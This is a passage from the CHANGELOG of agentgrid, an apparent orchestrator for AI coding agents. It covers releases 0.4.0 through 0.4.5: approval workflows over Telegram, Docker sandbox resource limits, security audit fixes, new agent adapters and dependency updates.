  `docs/monitoring.md`: Prometheus scrape config, the full metric
  reference table (real metric names/labels from `/metrics`), alerting
  rules (queue starvation, outbox backlog, stale backups, SQLite
  contention) and a ready-to-import dashboard at
  `deploy/grafana-dashboard.json`.
- **Compatibility matrix (`docs/compatibility-matrix.md`, Plans
  6.13/6.14).** What CI actually covers per OS (Ubuntu 24.04 per-PR;
  Debian 12/13 nightly musl smoke; ARM64 QEMU nightly), what works by
  construction (xfs, Fedora/Rocky/Arch via musl), and honest Tier-3
  guidance (WSL2 in-distro with the ext4 rule, Alpine via the musl
  images, NixOS/no-systemd caveats).
- **TROUBLESHOOTING.md: enrollment / clone / adapter / TLS sections
  (Plan 3.8).** One-time token semantics + credential reuse, probed
  (not declared) adapter capabilities and the queued-not-failed
  scheduler behaviour for incompatible tasks, bare-mirror/lock
  recovery, rustls CA trust and reverse-proxy considerations.

- **Keyset pagination for `/v1/audit`.** `list_audit` gains a
  `(before_created_at, before_id)` cursor paging back through the
  newest-first trail; the route emits `next_cursor` while full pages remain
  and ignores half-cursors. The UI's Audit view pages via "Load more"
  instead of silently truncating at the server's 500-row cap. Covered by a
  new api test (no repeats/drops across pages, cursor lifecycle, `%2B`
  percent-encoding of rfc3339 timestamps).
- **`agentgrid_task_errors_total` metric.** Failed/cancelled task counts
  by `error_code` (full-table GROUP BY, empty label = unclassified) —
  keeps the Stage-12 `resource_limit:memory` vs `agent_failed` split
  alertable in Prometheus.
- **Telegram gateway maturation.** New `/approvals` command (pending
  permission queue, newest first) plus `/allow <id>` / `/deny <id>`
  answering through the CP's approval endpoints — the "human gates" are
  now operable from the phone, not just the web UI.
- **Native Telegram notifications.** `AGENTGRID_NOTIFY_WEBHOOK` pointing
  at `https://api.telegram.org/bot<token>/sendMessage?chat_id=<n>` now
  sends the Bot API shape (`{chat_id, text}` with a human-readable
  status line) instead of the generic JSON document. Every other URL
  (ntfy.sh, custom) keeps the old generic POST.
- **Inline approval buttons in the Telegram gateway.** `/approvals` now
  attaches an inline keyboard — one `✅ Allow / ❌ Deny` row per pending
  entry — and the gateway handles `callback_query` taps (`ag:allow:<id>`
  / `ag:deny:<id>`): answers the approval, acks the tap via
  `answerCallbackQuery` and posts the outcome back to the chat. The
  plain `/allow` / `/deny` commands remain as a fallback.
- **`AGENTGRID_TELEGRAM_API` env override** for the gateway's Bot API
  base (default `https://api.telegram.org`) — points the gateway at a
  self-hosted Bot API server, and powers the new process-based E2E
  (`tests/e2e/run-telegram-gateway.sh` + `mini-telegram-bot.py`, wired
  into the CI e2e-failinject job): asserts the approvals listing carries
  the permission and the keyboard, and a deny tap resolves the approval
  CP-side.
- **Web UI overhaul.** Grouped sidebar navigation with a mobile burger menu
  (replacing the overflowing 20-button topbar), `aria-current` markers and a
  pending-approvals badge refreshed over the change stream; global toasts for
  action feedback (approve/deny/revoke/drain); light theme with a persisted
  toggle; relative timestamps (`2m ago`) in dashboard/approvals/nodes/audit;
  a tasks-finished-per-hour sparkline card; hotkeys (`n` → new task, `/` →
  focus search); dynamic `document.title`; an inline SVG favicon; table
  skeletons with a reduced-motion-aware shimmer; server-side "Load more" in
  Audit; a render cap + IntersectionObserver scroll-up sentinel in the task
  log view (no more jank on thousands of lines); a "Page not found" notice
  for unknown hashes. Frontend test suite grows to 20 vitest cases
  (`fmtAgo`/`fmtTime`).
- **Per-attempt resource limits on the Docker sandbox (Stage 12 / ADR
  0003).** The profile's `ResourceLimits { memory_max, cpu_quota_percent,
  tasks_max }` now reach the container: `sandbox_prefix`/`sandbox_command`
  accept a `limits` argument and `docker_run_head` maps it to
  `--memory/--cpus/--pids-limit` (CPUQuota 150% → `--cpus 1.50`). Set fields
  override the node-wide env knobs per attempt; unset fields keep the env
  fallback. Both spawn paths ride it — the wrapper path via
  `SpawnRequest.limits`, the ACP path via the fetched CP profile (which
  previously had no limits at all).
- **OOM-killed attempts now report `resource_limit`, not `agent_failed`** —
  the exit-137 of an OOM kill is indistinguishable from a crash at the exit
  code level. After a sandboxed attempt exits, the node asks the runtime
  (`docker inspect -f {{.State.OOMKilled}}`) and upgrades the outcome to the
  first-class `resource_limit:memory` error code, so a hit ceiling is
  distinguishable from an agent crash (e.g. never auto-retry an OOM). To keep
  the container inspectable, named per-attempt containers are no longer
  `--rm` (the OOM inspect raced auto-removal); transient probes (validation/
  eval) keep `--rm`, and cancel/timeout plus the startup sweep still reap.
- **Mock adapter `oom:<mb>` command** — allocates and touches `<mb>` MiB so
  the memory limit trips deterministically (E2E fixture, no LLM).
- **E2E `tests/e2e/run-oom-limit.sh`** — process-based CP+node with a
  Docker-sandboxed attempt (`--memory 64m`): mock `oom:512` → runtime OOM
  kill → attempt `failed` with `error_code=resource_limit:memory`. Wired
  into the CI `e2e` job (`AGENTGRID_SANDBOX_IMAGE=ag-node:test`); skips
  cleanly when docker is unavailable.

### Fixed

- **The crate now compiles on Windows (local dev).** `statvfs`
  (artifact-root free-space probe) and the `flock` instance-lock are
  linux-only; both are now `#[cfg]`-gated with a conservative fallback
  (assume "disk not full" / skip the lock). Production deploys are
  unaffected.
- **Dead CSS variables in the web panel** — `--text`/`--bg2` never existed
  (now `--fg`/`--panel2`); duplicated `.cards`/`.card` and `.badge` blocks
  merged into one source of truth (the workflow-viewer overrides silently
  re-styled every badge on the page).

## [0.4.5] - 2026-09-08

### Changed

- **rand 0.8 → 0.10 and sha2 0.10 → 0.11 (workspace crates).** rand 0.10
  moved `random`/`random_range` onto `RngExt` and thread_rng → `rng()`;
  digest 0.11 dropped `LowerHex` on the output array, so the shared
  `sha256_hex` hex-encodes explicitly — output pinned by a FIPS 180-4
  vector test (audit X-D1: the hash round-trips CP↔node). Cargo.lock
  regenerated on the CI runner (`lock-regen` workflow, one-shot).
- **jsonwebtoken stays on 9.x.** An 11.x bump (rust_crypto backend) was
  attempted and reverted: the backend feature set re-introduces `rsa`
  (RUSTSEC-2023-0071, no patch — we only use HS256, but the supply-chain
  gate fails on any unpatched critical), and cargo-deny 0.20.2 cannot
  resolve the workspace graph with the new feature pin
  (`unresolved-workspace-dependency` on every path dep). Revisit when
  cargo-deny fixes workspace-dep resolution or jwt ships an HS256-only
  backend feature.

### Fixed

- **Bulk scheduler prefetch covered the wrong tasks when earlier queue
  rows were ineligible (audit X-S1).** The prefetch keyed the first `cap`
  queue rows while the loop scanned past skipped ones — any task past the
  prefix shipped with missing role/count/eval/repo data (non-read-only
  verifier, retry number 1, empty eval suite, blank repo). The loop now
  pre-filters eligible candidates (pure row data, no DB) and the prefetch
  covers exactly them; the shared empty guard also closes the `IN ()`
  syntax error on an empty queue or all-ineligible prefix.
- **Zero-step workflow runs 500'd their projection (audit X-C3)** —
  `step_run_id IN ()` is a SQLite syntax error. Returns the empty map like
  the old per-step loop.
- **Diff secrets were matched only at line start (audit X-C4)** — real
  diffs embed keys after `=`/`"`/space and never fired. Matching is
  substring now (the length gate still filters short accidental hits).
- **Agent-controlled patch bytes could panic the scanner on truncation
  (audit X-C5)** — both `truncate` helpers now cut on char boundaries.
- **Adapter-env listing ordered globals arbitrarily (audit X-C6)** — the
  `ORDER BY (node_id IS NULL)` predicate never matched (`''`, not NULL).
  Matches the `(node_id = '')` predicate the effective-entries query uses.
- **Completion redelivery re-ran diff/scope scans and re-pushed the
  operator (audit X-C7).** A new idempotent guard (marker scan rows in the
  event stream) runs scans and the terminal notify once per attempt.
- **Legacy CP polls wiped the node's proxy pool and managed env every
  cycle (audit X-N1b).** Both fields document Empty=keep current, but the
  node replaced them with the delivered (empty) lists; delivery now skips
  empties.
- **Fail-open restricted egress without a proxy URL (audit X-N2/X-N3).**
  Attaching to the egress bridge with no filtering URL is unfiltered
  internet — restricted now requires network AND URL, else collapses to
  `none`; `resolved_network_mode` mirrors it and the isolation gauge
  reports the truthful value.
- **Sandboxed agents received no credentials, proxy or managed env at all
  (audit X-N3b).** `SpawnRequest.env` only reached the `docker` client
  process; the attempt env now also lands in the container via `--env`
  (ACP path included via `sandbox_command`), while probes keep `&[]`.
- **The GitHub push token rode in argv (audit X-N6)** — world-readable in
  `/proc/<pid>/cmdline`. It travels through a 0600 askpass helper now;
  repo/branch are validated up front (`owner/name`, no option-injection),
  and same-repo PR heads fall back to the bare branch.
- **Validation-feedback retries dropped the project brain (audit X-N8)** —
  rebuilt from the base prompt only. The brain block carries forward.
- **The brain block now states its provenance (audit X-N12)** — same trust
  tier as AGENTS.md, repo-provided convention.
- **Aider safe mode no longer matches its docs (audit X-N7)** — the
  documented `--no-git --chat-mode=chat` restores `--no-git`.

## [0.4.4] - 2026-09-03

### Added
- **Host-memory scheduling gate**: nodes report `MemAvailable` in every
  heartbeat; the CP skips assignment when it is known and below
  `AGENTGRID_MIN_FREE_MEM_MB` (default 1024 MiB). 0 = not reported
  (legacy nodes) — admitted. Migration `0082_mem_available.sql`.

- **CP-managed adapter env** (`ag adapter-env ls/set/rm`, `/v1/adapter-env`):
  key/value pairs (adapter-scoped or `*`, global or per-node) pushed to
  nodes in poll responses and injected into attempt process env. Enables
  pointing adapters at non-default endpoints from the control plane —
  e.g. Claude Code via a third-party gateway:
  `ag adapter-env set claude ANTHROPIC_BASE_URL https://agentrouter.org`,
  `… set claude ANTHROPIC_AUTH_TOKEN sk-…`. Local `AGENTGRID_ADAPTER_ENV`
  wins on key collision. Migration `0081_adapter_env.sql`.
- **Heartbeat proxy failover**: heartbeats rotate through the proxy pool
  on connect/timeout, same as the poll loop.
- **Beta lift**: schedules / plan expansion / `zeroshot` cluster adapter /
  shared task-group context now publish a beta contract (ADR 0014).
- **Adapter: pi** — `adapter-pi` wraps `pi --mode json -p` and translates
  documented JsonAgentSessionEvent events into the contract. Verified against
  a live pi session on this box.
- **Adapter: aider** — `adapter-aider` runs `aider -m` in unattended mode;
  plain-text sessions surface as `log`/`progress` events (token summary);
  `--yes-always` gated on `AGENTGRID_UNSAFE_UNATTENDED` (without it, aider
  runs read-only `--chat-mode chat`). Binary resolution falls back to
  `python3 -m aider` when the bare binary is not on PATH.
- **Adapter: codex** — new `adapter-codex` binary wraps `codex exec --json`,
  translating `item.completed` / `turn.completed` events into the agentgrid
  contract. Safety ladder mirrors the claude adapter: default `--sandbox
  workspace-write`, `AGENTGRID_UNSAFE_UNATTENDED=1` switches to
  `--dangerously-bypass-approvals-and-sandbox`. `AGENTGRID_CODEX_BIN`,
  `CODEX_MODEL` and CP-managed adapter env cover binary/model/key
  configuration; the provably-not-on agentrouter quirk (no `/v1/responses`)
  is documented in `docs/adapters.md`.
- **Workflows + skills/MCP → beta**: ADR 0013 freezes the DAG/schedule/run
  contract and the skill registry DTOs; README maturity table updated.
- **Host-disk scheduling gate**: scheduler also rejects assignment when the
  node reports less than `AGENTGRID_MIN_FREE_DISK_MB` (default 2048 MiB) free
  on its workspace root; 0 = unknown -> admit. Nodes expose
  `mem_available_mb` alongside `free_disk_mb` in `/v1/nodes`, the web nodes
  table and `ag nodes show`; `node eligibility` now narrates low-mem /
  low-disk as visible skip reasons instead of a silently idle queue.
- **Proxy health prober** (`AGENTGRID_PROXY_PROBE_SECS=60`, `0` disables):
  node TCP-probes pool entries; revived proxies get traffic again early,
  dead ones stay quarantined without waiting out the full TTL. E2E covers
  kill → failover → revive → return.

## [0.4.3] — 2026-09-02

### Added

- **CP-managed egress proxy pool with failover.** `ag proxy ls/add/rm`
  (`/v1/proxies`) registers proxy URLs (global pool or `--node`-scoped);
  nodes receive their effective list in every poll response and route all
  egress through it — CP traffic (poll/WS fallback), GitHub API write-back
  (PR/issue comments), and attempt env (`HTTP(S)_PROXY`/`ALL_PROXY`
  injected into adapter + sandboxed-container processes). On a
  connect/timeout failure the node marks the proxy dead (5-minute
  quarantine) and rotates to the next URL; with the whole pool dead it
  falls back to direct egress. Node-level override:
  `AGENTGRID_PROXY_URLS=url1,url2` ignores the CP list. WS connect itself
  is not proxied (tokio-tungstenite has no CONNECT support) — poll
  fallback covers proxied environments.
- **Web UI proxy page** (`#/proxies`): list/add/remove pool entries.
- **E2E proxy failover test** (`tests/e2e/run-proxy-failover.sh`): node
  rotates proxies when the active one dies mid-run.
- **Sandbox cold-start benchmark** (`tests/e2e/measure-sandbox-coldstart.sh`).

### Docs

- ADR 0012 (egress proxy pool); `docs/ROADMAP.md` — tracked status summary
  of the exhausted competitor roadmap; agent-ops proxy ops section.

### Maintenance

- control-plane `store.rs` split: 3 750 lines of inline tests moved to
  `store/tests.rs` (968-line module left).
- CLI `main.rs` 3 808 → 1 985 lines: `nodes.rs` + `registry.rs` extracted.
- node-daemon `git.rs` test suite extracted to `git/tests.rs`.

## [v0.4.2] — 2026-08-31

### Added

- **Web UI test suite**: vitest + 7 tests over the unified-diff parser
  (`parsePatchLines`, multi-file hunks / renames / no-newline markers),
  wired into the CI web job.
- **RSS budget E2E gate** (`tests/e2e/run-rss-budget.sh`): asserts the
  AGENTS.md budgets (node idle ≤25 MiB, node streaming ≤60 MiB, CP
  ≤64 MiB) against live processes; replaces the manual rm-rss-test.sh.
- **Store race test**: 8 concurrent nodes racing one pending task must
  yield exactly one assignment (double-assign regression guard).
- **Flush throughput probe** (`tests/e2e/measure-flush.sh`): one-off
  chatty-adapter benchmark; debug build measured ~363 events/s
  end-to-end (20 000 events).
- **scripts/cleanup.sh**: codifies the dev-box disk hygiene (target
  intermediates, aged /var/tmp leftovers, optional --full/--docker/--npm).

### Changed

- **Node poll loop backs off exponentially** on failures (3s → 24s cap,
  resets on success) instead of hammering a down control plane every
  2–3 seconds.
- **Event outbox group-fsync** (`AGENTGRID_OUTBOX_FSYNC_MS`, default
  100 ms; 0 restores fsync-per-event): chatty-adapter throughput
  363 → ~870 events/s (20 000-event mock task). Machine-crash loss
  window is now ≤ the interval; process-crash durability is unchanged
  and acked events always re-anchor an fsync.

### Fixed

- **Drain E2E was silently broken**: it POSTed the drain flag as a JSON
  body while the API reads `?drain=` query params — the "undrain" step
  actually drained. The script now passes the query param, and undrain
  additionally `notify_waiters()` so parked schedulers wake immediately.

### Docs

- ADR 0001 node-channel row marked superseded by ADR 0009 (WebSocket is
  the primary channel with long-poll fallback).
- README gains a **single-binary quickstart** (download release tarball →
  run → setup in the embedded UI) and the maturity table now reflects the
  UI being embedded in the binary.

### Maintenance

- Dead RUSTSEC-2023-0071 suppression removed from deny.toml and
  supply-chain.yml (sqlx 0.9 no longer pulls `rsa` transitively).

## [v0.4.1] — 2026-08-30

### Added

- **Release workflow: boot-the-binary sanity gate in publish** — the
  packaged x86_64-musl tarball is started on the runner and must answer
  `/health/ready` and serve the embedded UI before signing/publishing.
- **Approvals UI: bulk-approve all pending** with a confirmation modal.
- **New Task: live request preview** (the exact JSON POSTed, incl. via
  consensus fan-out and GitHub write-back).

### Fixed

- **Musl scratch image no longer boots to a missing data dir.** Dropping
  the `web/dist` copy (now embedded) also removed the only step that
  created `/var/lib/agentgrid`; the container crashed opening the SQLite
  db. The dir is materialized from the builder stage.
- **Release tarballs carry the exec bit again.** download-artifact v4
  strips modes — the v0.4.0 assets shipped 644 binaries. (On v0.4.0 run
  `chmod +x` after untarring.)

### Maintenance

- `docs/plans/0.3-websocket-and-scale.md` removed (shipped by v0.4.0).
- `.dockerignore` added (target/, node_modules, .git, dbs, plan docs) —
  smaller build contexts.
- Release workflow: cosign sign-blob now retries up to 3× on transient
  Sigstore timestamp-service failures.
- Release workflow: `chmod +x` before packaging — download-artifact v4
  strips the exec bit, so the v0.4.0 tarballs shipped non-executable
  binaries (fixed above).

## [v0.4.0] — 2026-08-29

### Added

- **Web UI embedded into the control-plane binary (rust-embed).**
  `agentgrid-control-plane` now serves the full React UI with no side
  files: release binaries, containers and bare checkouts all show the UI
  out of the box. Priority is unchanged — `AGENTGRID_WEB_ROOT` overrides,
  then an exe-relative `web/dist`, then the embedded assets. SPA fallback,
  security headers (`CSP`/`nosniff`/`DENY`), `no-cache` for index.html and
  immutable caching for hashed assets are shared between the filesystem
  and embedded paths; a build.rs placeholder keeps bare `cargo build`/
  `cargo test` working without the npm step.
- **Web UI parity push — the operator surface no longer CLI-only.** New
  panels: Users (list + create), Agents (register + action trail), Agent
  Profiles (revisions + activate), Learnings (add/approve/revoke/delete per
  repo), Conversations (list + multi-turn chat), Shared Context (per-group
  key/value notes), MCP servers (registry + delete), Repositories (add),
  Admin (SQLite backup + storage GC dry-run/run + autonomy policy dry-run),
  Workflow authoring (template create from steps + fire run + interval
  schedules).
- **Nodes panel:** one-shot enrollment-token minting (copyable) and
  per-node credential-pool usage (env / token idx / attempts / rate-limits).
- **Opencode profiles:** A/B rollout via `assign-percent` directly on the
  profile card.
- **New Task form: full `CreateTaskRequest` surface** — advanced section
  with base_commit, network_mode, security_profile, max_attempts,
  ACP session resume, task group, agent attribution, opencode model
  overrides, GitHub write-back (repo/issue/base-ref) and multi-adapter
  consensus runs (N tasks, one group id — same semantics as
  `ag run --consensus N --models …`).
- **Task details: editable tags** (add/remove chips inline).
- **API: `GET /v1/conversations`** — list conversations newest-first (the
  route previously only supported create/show-per-id; store gains
  `list_conversations`).

### Removed

- **Meta-plan docs trimmed from the repo.** Completed or superseded planning
  files removed to cut documentation noise for new readers (git history
  retains them): `agentgrid-hardening-plan.md` (641/642 items done; the one
  deferred item moved to issue #52), `docs/plans/0.2-completion.md` (plan
  fully delivered), `docs/plans/0.4-production-ready.md` (was already
  deprecated — k8s/Postgres path rejected against the SQLite-only
  constraints), `docs/plans/windows-deploy-*.md` (Windows is not a supported
  target; unreferenced). The gitignored competitor roadmaps stay.

### Security

- **RUSTSEC-2025-0134 closed: rustls-pemfile dropped from the workspace.**
  The TLS loader now uses `rustls-pki-types`' `PemObject` (pki-types ≥ 1.11,
  already in the rustls 0.23 graph) for cert/key PEM parsing; the archived
  crate is gone from the dependency tree and the advisory ignore removed
  from `deny.toml`. For a rustls-only project this was the most
  supply-chain-sensitive RUSTSEC warning on the board.

### Fixed

- **GitHub Release body was empty for tagged releases.** The release
  workflow extracted the `## [vX.Y.Z]` section with an exact `$0 ==` awk
  comparison, but real headers carry a suffix ("## [v0.3.9] — 2026-08-29"),
  so every tagged release published an empty body ("No changelog entries").
  Now a prefix match, verified against the v0.3.9 section.

### Added

- **Image smoke test in CI (`tests/e2e/run-image-smoke.sh`).** Boots the
  built images and verifies liveness end to end: the musl control-plane
  (`FROM scratch`, no shell — deliberately no HEALTHCHECK) must serve
  `/health/ready` and a setup+login+task-list round trip on a real volume;
  the glibc control-plane and node-daemon must reach docker `Health=
  healthy` via their HEALTHCHECKs. Catches the v0.3.7 bug class (a
  HEALTHCHECK that could never succeed in its own image) at CI time.
- **Scope-creep guard integration test (false-positive cases).** Drives
  the scan through `TaskLifecycleService::complete_attempt` like the HTTP
  layer: one `scope_creep` audit event for an unrequested `md5sum` tool
  call; silence when the prompt mentions hashing; silence for hash-free
  attempts.
- **Property-style test for the agent-budget write-gate race.** Deterministic
  (workers × max_tasks) grid asserting concurrent attributed creations let
  exactly `min(workers, max_tasks)` through and spend exactly that many —
  the check-then-act race class from the v0.3.6 audit.

### Maintenance

- **Transitive RUSTSEC advisories patched via Cargo.lock:** event-listener
  5.4.1 → 5.4.2 (unsound `StackSlot` `!Send` crossing, RUSTSEC-2026-0221;
  via sqlx-core) and lru 0.18.1 → 0.18.3 (use-after-free in
  `LruCache::pop()` panic path, RUSTSEC-2026-0253; via ratatui/TUI). Both
  fix-release-only bumps, no code change. Issues #38/#39 closed.
- **Repo description + topics set** (`rust`, `ai-agents`, `orchestrator`,
  `llm`, `coding-agents`); previously empty.
- **README: "Why this instead of k8s Jobs + cron" section on the first
  screen** — the trust/review/zero-deps/human-gate story before any install
  steps; status line un-staled (0.3.2 → 0.3.9).

> Older release notes (v0.3.x and earlier) live in CHANGELOG-archive.md.
